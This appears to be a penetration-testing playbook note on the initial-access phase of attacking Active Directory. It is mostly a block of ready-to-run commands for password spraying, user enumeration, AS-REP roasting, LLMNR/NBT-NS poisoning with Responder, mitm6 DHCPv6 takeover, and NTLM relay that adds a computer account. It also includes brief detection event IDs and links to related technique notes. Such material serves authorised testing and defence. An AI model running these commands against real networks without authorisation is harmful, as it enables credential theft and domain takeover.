---
note_id: AD-P2
title: "Initial Access & Foothold"
type: phase_moc
impact_tier: moc
canvas_node_id: c153f26ba19d
tags: [active-directory, phase-moc]
aliases: ["Initial Access & Foothold"]
---

# Initial Access & Foothold

---

### Objective
Obtain the first valid credential or session without privileges.

### Attack surface
Username harvesting → **password spraying** (respect lockout policy) → **AS-REP roasting** → **anonymous LDAP/SMB** → **LLMNR/NBT-NS poisoning + relay**.

### Exhaustive commands
```bash
# ── Password policy (lockout threshold) ──────────────────────────────
nxc smb 10.10.10.5 -u lowpriv -p '' --pass-pol

# ── Username enumeration ──────────────────────────────────────────────
kerbrute userenum -d corp.local users.txt --dc 10.10.10.5

# ── Password spraying (one password, many users) ─────────────────────
nxc smb 10.10.10.0/24 -u users.txt -p 'Spring2026!' --continue-on-success
kerbrute passwordspray -d corp.local users.txt 'Spring2026!' --dc 10.10.10.5

# ── AS-REP roasting (no creds needed) ────────────────────────────────
impacket-GetNPUsers corp.local/ -usersfile users.txt \
  -dc-ip 10.10.10.5 -format hashcat -outputfile asrep.txt
nxc ldap 10.10.10.5 -u lowpriv -p '' --asreproast asrep.txt

# ── LLMNR / NBT-NS poisoning ─────────────────────────────────────────
responder -I eth0 -wrv

# ── mitm6 (DHCPv6 / DNS takeover) ────────────────────────────────────
mitm6 -d corp.local

# ── NTLM relay (after poisoning) ─────────────────────────────────────
ntlmrelayx.py -t smb://10.10.10.5 -smb2support
ntlmrelayx.py -t ldaps://10.10.10.5 --add-computer PWNED
```

### Detection
**4625/4771 bursts**, **4768 `PreAuthType=0`** for AS-REP, LLMNR/NBT-NS responses from a non-DNS host, and NTLM relay traffic to LDAP/SMB.

---

## Connections
- **Parent MOC:** [[02 - Initial Access & Foothold]]
- **Upstream / Prerequisites:** [[01 - Reconnaissance & Enumeration]] *(Stage 1 -> 2)*
- **Downstream / Next Steps:** [[03 - Credential Access]] *(Stage 2 -> 3)*

### Techniques in This Phase
- [[NTLM reflection]] (`AD-2-01`)
- [[Kerberos CNAME-abuse relay to ADCS (ESC8)]] (`AD-2-02`)
- [[Coerced authentication to NTLM relay]] (`AD-2-03`)
- [[Password spraying]] (`AD-2-04`)
- [[AS-REP roasting]] (`AD-2-05`)
- [[Kerberoasting]] (`AD-2-06`)
- **Visual Map:** [[AD.canvas]]
